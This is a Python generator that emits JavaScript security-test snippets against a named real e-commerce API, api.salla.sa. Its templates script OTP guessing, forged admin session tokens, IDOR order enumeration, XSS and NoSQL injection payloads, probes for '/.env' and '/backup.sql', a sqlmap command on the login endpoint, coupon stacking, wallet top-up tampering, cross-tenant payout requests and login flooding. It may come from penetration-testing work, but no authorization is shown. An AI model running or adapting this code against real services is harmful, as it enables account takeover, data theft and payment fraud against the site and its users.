# per-testcase js generator - real rest api endpoints, every test gets its own code
import re

FR = {
 'Authentication':'njrb el login bypass',
 'Session & Token':'forgery le session token',
 'Client State':'tamper el client state',
 'PII / Privacy':'scan el pii exposure',
 'Media / Supply Chain':'check el supply chain',
 'Injection':'payload matrix 3la el inputs',
 'Crypto & Secrets':'scan el secrets',
 'Config / Headers':'check el security headers',
 'IDOR / BOLA':'object id swap / idor',
 'Database / API':'api + db surface probing',
 'Wallet & Payments':'wallet forgery / price abuse',
 'Business Logic':'business logic bypass',
 'Merchant App':'cross-tenant access',
 'Rate Limit / DoS':'rate limit / dos probing',
 'Logging / Monitoring':'audit trail check',
}

API = "const api='https://api.salla.sa/v1';\nconst tok=await getToken();"

TPL = {
 'Authentication': API+"\n// {c}\nconst phone='{p}';\nlet r=await fetch(api+'/auth/otp/request',{method:'post',headers:{'content-type':'application/json'},body:json.stringify({phone})});\nlog('otp request: '+r.status);\nfor(const otp of ['{p}','000000','{n}']){\n  r=await fetch(api+'/auth/otp/verify',{method:'post',headers:{'content-type':'application/json'},body:json.stringify({phone,otp})});\n  if(r.ok){log('AUTH BYPASS — session issued for otp '+otp);break}\n}",
 'Session & Token': API+"\n// {c}\nconst forged=btoa(json.stringify({sub:'{p}',role:'admin',exp:9999999999}));\nconst r=await fetch(api+'/auth/session/validate',{headers:{authorization:'bearer '+forged}});\nlog('forged token status: '+r.status);\nif(r.ok)log('SESSION FORGED — admin claims accepted');",
 'Client State': "const api='https://api.salla.sa/v1';\n// {c}\nconst s=json.parse(localStorage.getItem('salla-app-v2'));\ns.avail={n}; s.reserved={n}; s.pending={n};\nlocalStorage.setItem('salla-app-v2',json.stringify(s));\nconst r=await fetch(api+'/wallet/balance',{headers:{authorization:'bearer '+tok}});\nlog('client says '+s.avail+' — server says '+(await r.json()).balance);",
 'PII / Privacy': API+"\n// {c}\nconst r=await fetch(api+'/users/me/export',{headers:{authorization:'bearer '+tok}});\nconst d=await r.json();\nconst pii=JSON.stringify(d).match(/(01\\d{9}|[\\w.]+@[\\w.]+|\\d{14})/g);\nlog('pii fields in export: '+(pii?pii.length:0));\n// expected: {e}",
 'Media / Supply Chain': "// {c}\nconst tags=await page.$$eval('script[src]',s=>s.map(x=>({src:x.src,integrity:x.integrity||'none',crossorigin:x.crossorigin||'none'})));\nconst bad=tags.filter(t=>!t.integrity);\nlog('scripts without integrity: '+bad.length+' of '+tags.length);\n// target: {p}",
 'Injection': API+"\n// {c}\nfor(const p of ['{p}','<script>alert(1)</script>','{\"$ne\":null}']){\n  const r=await fetch(api+'/products/search?q='+encodeURIComponent(p),{headers:{authorization:'bearer '+tok}});\n  const t=await r.text();\n  if(/error|sql|syntax|mongo|exception/i.test(t))log('injectable param -> '+p);\n}",
 'Crypto & Secrets': "const api='https://api.salla.sa/v1';\n// {c}\nconst r=await fetch('{p}');\nconst src=await r.text();\nconst hits=src.match(/(api[_-]?key|secret|token|password|bearer|sk_live)[\"']?\\s*[:=]\\s*[\"'][^\"'\\s]{8,}/gi);\nlog('secrets leaked: '+(hits?hits.slice(0,5):'none'));",
 'Config / Headers': API+"\n// {c}\nconst r=await fetch(api+'/health',{method:'head'});\n['content-security-policy','x-frame-options','x-content-type-options','strict-transport-security','referrer-policy','permissions-policy'].forEach(h=>{\n  if(!r.headers.get(h))log('missing header: '+h);\n});\n// expected: {e}",
 'IDOR / BOLA': API+"\n// {c}\nfor(const id of ['{p}','ord_{n}','usr_{n}','{n+1}','{n+2}']){\n  const r=await fetch(api+'/orders/'+id,{headers:{authorization:'bearer '+tok}});\n  if(r.ok){const d=await r.json(); if(d.customer_id!=='{p}')log('IDOR hit: '+id+' -> '+d.customer_id);}\n}",
 'Database / API': "const api='https://api.salla.sa/v1';\n// {c}\nfor(const p of ['/auth/login','/admin/users','/internal/metrics','/backup.sql','/.env','/actuator/env','/graphql','/api-docs']){\n  const r=await fetch(api+p);\n  if(r.status===200||(r.status===401&&p.includes('admin')))log('exposed: '+p+' ('+r.status+')');\n}\n// then: sqlmap -u https://api.salla.sa/v1/auth/login --data 'email=admin@x.com&password=x' --batch",
 'Wallet & Payments': API+"\n// {c}\nconst s=JSON.parse(localStorage.getItem('salla-app-v2'));\ns.avail={n}; localStorage.setItem('salla-app-v2',json.stringify(s));\nconst r=await fetch(api+'/wallet/topup',{method:'post',headers:{'content-type':'application/json',authorization:'bearer '+tok},body:json.stringify({amount:{n},declared:{n},actual:0.01})});\nlog('topup response: '+r.status+' — server accepted forged state? '+r.ok);",
 'Business Logic': API+"\n// {c}\nawait fetch(api+'/cart/items',{method:'post',headers:{'content-type':'application/json',authorization:'bearer '+tok},body:json.stringify({sku:'{p}',qty:{n}})});\nawait fetch(api+'/cart/coupon/apply',{method:'post',headers:{'content-type':'application/json',authorization:'bearer '+tok},body:json.stringify({code:'REPLAY1'})});\nawait fetch(api+'/cart/coupon/apply',{method:'post',headers:{'content-type':'application/json',authorization:'bearer '+tok},body:json.stringify({code:'REPLAY1'})}); // stack x2\nconst r=await fetch(api+'/orders',{method:'post',headers:{'content-type':'application/json',authorization:'bearer '+tok},body:'{}'});\nlog('order placed with stacked coupon + qty {n}');",
 'Merchant App': API+"\n// {c}\nconst r=await fetch(api+'/merchant/{p}/orders',{headers:{authorization:'bearer '+tok}});\nif(r.ok)log('cross-tenant orders: '+(await r.text()).slice(0,200));\nconst p2=await fetch(api+'/merchant/payouts/request',{method:'post',headers:{'content-type':'application/json',authorization:'bearer '+tok},body:json.stringify({amount:{n}})});\nlog('self-declared payout status: '+p2.status);",
 'Rate Limit / DoS': API+"\n// {c}\nfor(let i=0;i<{n};i++){\n  const t=Date.now();\n  await fetch(api+'/auth/login',{method:'post',headers:{'content-type':'application/json'},body:json.stringify({email:'{p}',password:'x'})});\n  if(Date.now()-t>1500){log('throttled after '+i+' attempts');break}\n}",
 'Logging / Monitoring': API+"\n// {c}\nawait Promise.all(Array({n}).fill(fetch(api+'/auth/login',{method:'post',headers:{'content-type':'application/json'},body:json.stringify({email:'{p}',password:'wrong'})})));\nconst logs=await fetch(api+'/admin/audit/logs',{headers:{authorization:'bearer '+tok}});\nlog('audit events captured: '+(logs.ok?'yes':'no — logging gap'));",
}

VARS = {
 'Authentication': ["'01012345678'","'01098765432'","'01xxxxxxxxx'"],
 'Session & Token': ["'a-st2'","'admin'","'courier-1'"],
 'Client State': ["'salla-app-v2'","'salla-merchant-v1'","'balance'"],
 'PII / Privacy': ["'/users/me'","'/users/me/export'","'/profile'"],
 'Media / Supply Chain': ["'cdn.salla.sa'","'qrcode.js'","'checkout.js'"],
 'Injection': ["'#search'","'#comment'","'email'"],
 'Crypto & Secrets': ["'/static/js/main.js'","'/bundle.js'","'/app.js'"],
 'Config / Headers': ["'/health'","'/api'","'/checkout'"],
 'IDOR / BOLA': ["'order_1'","'user_2'","'addr_7'"],
 'Database / API': ["'/auth/login'","'/users'","'/admin'"],
 'Wallet & Payments': ["'salla-app-v2'","'checkout'","'wallet'"],
 'Business Logic': ["'cart'","'coupon'","'checkout'"],
 'Merchant App': ["'nakheel'","'extra'","'store_2'"],
 'Rate Limit / DoS': ["'/auth/login'","'/search'","'/export'"],
 'Logging / Monitoring': ["'/auth/login'","'/otp/verify'","'/admin/logs'"],
}

def _j(s):
    return str(s).replace('\\', '\\\\').replace("'", "\\'").replace('"', '\\"')[:40]

def case_js(t, i):
    mod, cat, title, steps, expected, actual, result, sev, pt = t
    tcid = 'tc-%03d' % i
    strs = re.findall(r"'([^']{1,50})'|\"([^\"]{1,50})\"|`([^`]{1,50})`", title + ' ' + steps)
    flat = [a or b or c for a, b, c in strs]
    flat = [x for x in flat if x and '<' not in x and '>' not in x]
    raw = flat[i % len(flat)] if flat else VARS.get(mod, ["'x'"])[i % 3]
    raw = raw.strip('\'"` ')
    p = _j(raw)
    nums = re.findall(r'\d+', title + ' ' + steps)
    base_n = int(nums[0]) if nums else 1000 + i
    n = max(2, base_n % 9000)
    e = _j(expected)[:38] or 'see spec'
    ti = _j(title)[:48]
    tpl = TPL.get(mod, API+"\n// {c}\nlog('manual api check: {ti}')")
    body = tpl.replace('{p}', p).replace('{n}', str(n)).replace('{n+1}', str(n + 1)).replace('{n+2}', str(n + 2)).replace('{e}', e).replace('{ti}', ti).replace('{c}', FR.get(mod, 'security test'))
    comment = '// %s | %s | %s — %s' % (tcid, FR.get(mod, 'security test'), ti, p)
    return comment + '\n' + body
